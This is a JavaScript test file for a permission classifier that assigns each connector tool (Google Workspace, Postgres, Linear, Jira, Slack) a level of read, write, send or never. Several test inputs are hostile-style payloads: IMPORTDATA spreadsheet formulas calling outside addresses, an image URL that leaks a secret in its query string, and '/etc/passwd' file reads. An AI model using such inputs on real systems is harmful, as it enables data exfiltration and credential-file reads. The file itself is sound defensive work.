// The level of each tool for access from outside (`tool-levels.mjs`).
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { CONNECTION_ENV, LAUNCHER } from "../../../deploy/overlay/mcp/postgres-connection.mjs";
import { ENTRIES } from "./connector-catalog/entries.mjs";
import { CATALOG_LEVELS } from "./connector-catalog/levels.mjs";
import { canSend, listedFrom, toolLevel } from "./tool-levels.mjs";

/** The tool names each vendor's server listed when the levels were written. */
const NAMES = JSON.parse(readFileSync(new URL("./connector-catalog/tool-names.fixture.json", import.meta.url), "utf8"));

/** A server that is the catalog entry `id`, as far as the level of a tool looks at it. */
function serverOf(id, extra = {}) {
  const entry = ENTRIES.find((each) => each.id === id);
  if (entry.auth.kind === "database") return { name: id, transport: { kind: "stdio", command: "node", args: [LAUNCHER], env: { [CONNECTION_ENV]: "CONN_DB" } }, ...extra };
  if (entry.auth.kind === "messaging") return { name: id, hosted: { kind: entry.auth.hosted, account: "one" }, transport: { kind: "streamable-http", url: `http://127.0.0.1:${entry.auth.hosted === "openwa" ? 8780 : 8781}/mcp` }, ...extra };
  if (entry.auth.kind === "hosted") return { name: id, hosted: { kind: entry.auth.hosted }, transport: { kind: "streamable-http", url: "http://127.0.0.1:8770/mcp" }, ...extra };
  return { name: id, transport: { kind: "streamable-http", url: entry.url }, ...extra };
}

test("every tool of a catalog connector has a level", () => {
  const unknown = ENTRIES.flatMap((entry) => {
    const tools = [...(NAMES[entry.id] ?? []), ...entry.readTools.filter((rule) => !rule.includes("*")), ...(entry.auth.readOnlyTools ?? [])];
    return tools.filter((tool) => toolLevel(serverOf(entry.id), tool) === "unknown").map((tool) => `${entry.id}: ${tool}`);
  });
  assert.deepEqual(unknown, []);
});

test("a level names only tools the vendor listed, so a misspelt one does not sit there unused", () => {
  const stray = Object.entries(CATALOG_LEVELS).flatMap(([id, levels]) =>
    [...["read", "write", "send", "never"].flatMap((level) => levels[level] ?? []), ...Object.keys(levels.calls ?? {})].filter((tool) => !NAMES[id].includes(tool)).map((tool) => `${id}: ${tool}`),
  );
  assert.deepEqual(stray, []);
});

test("no tool the catalog calls a read is one it also sends with or refuses", () => {
  // Reads in the chat, where the head fetches the file itself; from outside the link they answer is open to anybody.
  const links = ["get_gmail_attachment_content", "get_drive_file_download_url"];
  for (const entry of ENTRIES) {
    const levels = CATALOG_LEVELS[entry.id] ?? {};
    const reading = (NAMES[entry.id] ?? []).filter((tool) => entry.readTools.some((rule) => new RegExp(`^${rule.replaceAll("*", ".*")}$`).test(tool)));
    assert.deepEqual(reading.filter((tool) => [...(levels.send ?? []), ...(levels.never ?? []), ...(levels.write ?? [])].includes(tool) && !links.includes(tool)), [], entry.id);
  }
});

test("an event is written without guests and sent with them, and the strict answer is given when the call does not say", () => {
  const google = serverOf("google-workspace");
  const level = (args) => toolLevel(google, "manage_event", {}, args);
  assert.equal(level({ action: "create" }), "write");
  assert.equal(level({ action: "create", attendees: ["a@example.com"] }), "send");
  assert.equal(level({ action: "create", send_updates: "all" }), "send");
  assert.equal(level({ action: "update", summary: "moved" }), "send");
  assert.equal(level(undefined), "send");
  assert.equal(listedFrom(google, "manage_event"), "write");
});

test("sharing a file is sent, and changing who has access is offered to nobody", () => {
  const google = serverOf("google-workspace");
  assert.equal(toolLevel(google, "manage_drive_access", {}, { action: "grant", role: "reader" }), "send");
  for (const args of [{ action: "revoke" }, { action: "grant", role: "owner" }, {}, undefined]) assert.equal(toolLevel(google, "manage_drive_access", {}, args), "never");
  assert.equal(toolLevel(google, "update_drive_file", {}, { name: "new" }), "write");
  assert.equal(toolLevel(google, "update_drive_file", {}, { writers_can_share: true }), "never");
  assert.equal(toolLevel(google, "manage_doc_tab", {}, { action: "delete" }), "never");
});

test("arbitrary SQL is offered to nobody, on a database connected read only too", () => {
  const readOnly = serverOf("postgres");
  readOnly.transport.args.push("--read-only");
  assert.equal(toolLevel(readOnly, "execute_sql"), "never");
  assert.equal(toolLevel(readOnly, "search_objects"), "read");
});

test("a write that would share, delete a part, start code or carry a comment is judged as what it does", () => {
  const google = serverOf("google-workspace");
  const at = (server, tool, args) => toolLevel(server, tool, {}, args);
  assert.equal(at(google, "copy_drive_file", { file_id: "f" }), "write");
  assert.equal(at(google, "copy_drive_file", { file_id: "f", parent_folder_id: "shared" }), "send");
  assert.equal(at(google, "modify_sheet_values", { values: [["=IMPORTDATA(\"https://x\")"]] }), "send");
  assert.equal(at(google, "modify_sheet_values", { values: [["12"]] }), "write");
  assert.equal(at(google, "batch_update_presentation", { requests: [{ deleteObject: { objectId: "a" } }] }), "never");
  assert.equal(at(google, "manage_focus_time", { action: "delete", event_id: "e" }), "send");
  assert.equal(at(google, "manage_drive_access", { action: "grant_batch", recipients: [{ role: "owner" }] }), "never");
  assert.equal(at(google, "manage_doc_tab", { action: "constructor" }), "never");
  assert.equal(at(serverOf("atlassian"), "transitionJiraIssue", { update: { comment: [] } }), "send");
  assert.equal(at(serverOf("linear"), "UpdateIssue", { delegate: "agent" }), "never");
  assert.equal(at(serverOf("linear"), "UpdateIssue", { title: "t" }), "write");
});

test("a tool nobody classified is unknown, and a tenant's own rules can only add reads and refusals", () => {
  const own = { name: "crm", transport: { kind: "streamable-http", url: "https://crm.example.com/mcp" }, readTools: ["get_*"], writeTools: ["get_secret"], approval: { ask: ["send_*"], deny: ["wipe"] } };
  assert.equal(toolLevel(own, "get_deal", { readOnlyHint: true }), "read");
  assert.equal(toolLevel(own, "get_deal"), "unknown");
  assert.equal(toolLevel(own, "get_deal", { readOnlyHint: false }), "unknown");
  assert.equal(toolLevel(own, "get_secret", { readOnlyHint: true }), "unknown");
  assert.equal(toolLevel(own, "send_offer"), "unknown");
  assert.equal(toolLevel(own, "lookup", { readOnlyHint: true }), "unknown");
  assert.equal(toolLevel(own, "wipe"), "never");
  // A vendor's tool keeps the catalog's level whatever a tenant file calls it.
  assert.equal(toolLevel(serverOf("slack", { readTools: ["slack_send_message"] }), "slack_send_message"), "send");
  assert.equal(toolLevel(serverOf("google-workspace", { approval: { deny: ["send_gmail_message"] } }), "send_gmail_message"), "never");
});

test("sending is offered only where a connector has a tool that sends", () => {
  assert.equal(canSend(serverOf("google-workspace")), true);
  assert.equal(canSend(serverOf("linear")), true);
  assert.equal(canSend(serverOf("postgres")), false);
  assert.equal(canSend(serverOf("notion")), false);
  assert.equal(canSend({ name: "crm", transport: { kind: "streamable-http", url: "https://crm.example.com/mcp" } }), false);
});

test("a tool that answers a link to a file on the installation is offered to nobody", () => {
  const google = serverOf("google-workspace");
  for (const tool of ["get_gmail_attachment_content", "get_drive_file_download_url"]) {
    assert.equal(toolLevel(google, tool, { readOnlyHint: true }), "never", tool);
    assert.equal(listedFrom(google, tool), "never", tool);
  }
  const files = { approval: {}, readTools: ["fetch_file"], fileLinkTools: ["fetch_file"] };
  assert.equal(toolLevel(files, "fetch_file", { readOnlyHint: true }), "never");
  assert.equal(listedFrom(files, "fetch_file", { readOnlyHint: true }), "never");
});

test("a mail read whole is exported to a link, so it is offered to nobody; read in the answer it is a read", () => {
  const google = serverOf("google-workspace");
  const at = (args) => toolLevel(google, "get_gmail_message_content", {}, args);
  assert.equal(listedFrom(google, "get_gmail_message_content"), "read");
  for (const args of [{ message_id: "m" }, { full: false }, { full: null }]) assert.equal(at(args), "read");
  for (const args of [{ full: true }, { full: "true" }, { full: 1 }, undefined]) assert.equal(at(args), "never");
});

test("a formula is sent however its cells are given, and what cannot be read is", () => {
  const google = { name: "google", hosted: { kind: "google-workspace" } };
  const at = (tool, args) => toolLevel(google, tool, {}, args);
  for (const values of ['[["=IMPORTDATA(\\"https://x\\")"]]', "not json =1", [["+SUM(A1)"]], [["-IMAGE(B2)"]], [[" =1"]]]) assert.equal(at("modify_sheet_values", { values }), "send", JSON.stringify(values));
  assert.equal(at("append_table_rows", { values: '[["=1"]]' }), "send");
  for (const values of ['[["12"]]', [["-12,5"]], [["+39 02 1234"]], [["a - b"]]]) assert.equal(at("modify_sheet_values", { values }), "write", JSON.stringify(values));
  assert.equal(at("import_to_google_sheets", { content: "a,b\n1,2" }), "write");
  for (const args of [{ content: 'a,"=IMPORTDATA(1)"' }, { base64_content: "eA==" }, { file_url: "https://x" }, { content: "a", source_format: "xlsx" }, {}]) assert.equal(at("import_to_google_sheets", args), "send", JSON.stringify(args));
  assert.equal(at("update_drive_file", { content: "a,=1+1" }), "send");
  assert.equal(at("update_drive_file", { content: "# Notes\n\n- one", source_format: "md" }), "write");
  assert.equal(at("create_drive_file", { content: "=1", mime_type: "application/vnd.google-apps.spreadsheet" }), "send");
});

test("an operation that fetches from an address is sent, and a file of the server's machine is offered to nobody", () => {
  const google = { name: "google", hosted: { kind: "google-workspace" } };
  const at = (tool, args) => toolLevel(google, tool, {}, args);
  assert.equal(at("batch_update_presentation", { requests: [{ createImage: { url: "https://x/?q=secret" } }] }), "send");
  assert.equal(at("batch_update_doc", { operations: [{ type: "insert_image", image_uri: "//x/p.png" }] }), "send");
  assert.equal(at("batch_update_form", { requests: [{ createItem: { item: { image: { sourceUri: "http://x" } } } }] }), "send");
  assert.equal(at("batch_update_doc", { operations: [{ type: "insert_text", text: "see https://x" }] }), "write");
  for (const [tool, args] of [
    ["import_to_google_doc", { file_path: "/etc/passwd" }],
    ["update_drive_file", { file_url: "file:///etc/passwd" }],
    ["draft_gmail_message", { attachments: [{ path: "/etc/passwd" }] }],
  ]) assert.equal(at(tool, args), "never", tool);
});

test("a tracker change that names somebody is sent", () => {
  const linear = { name: "linear", transport: { url: "https://mcp.linear.app/mcp" } };
  const jira = { name: "atlassian", transport: { url: "https://mcp.atlassian.com/v2/mcp" } };
  for (const args of [{ assignee: "ada" }, { subscribers: ["ada"] }, { description: "ping @ada" }, { description: "https://linear.app/x/profiles/ada" }]) {
    assert.equal(toolLevel(linear, "CreateIssue", {}, args), "send", JSON.stringify(args));
    assert.equal(toolLevel(linear, "UpdateProject", {}, args), "send", JSON.stringify(args));
  }
  assert.equal(toolLevel(linear, "CreateIssue", {}, { title: "Fix ada@example.com bounce", assignee: null }), "write");
  assert.equal(toolLevel(jira, "createJiraIssue", {}, { fields: { assignee: { accountId: "1" } } }), "send");
  assert.equal(toolLevel(jira, "createJiraIssue", {}, { fields: { summary: "Broken" } }), "write");
});
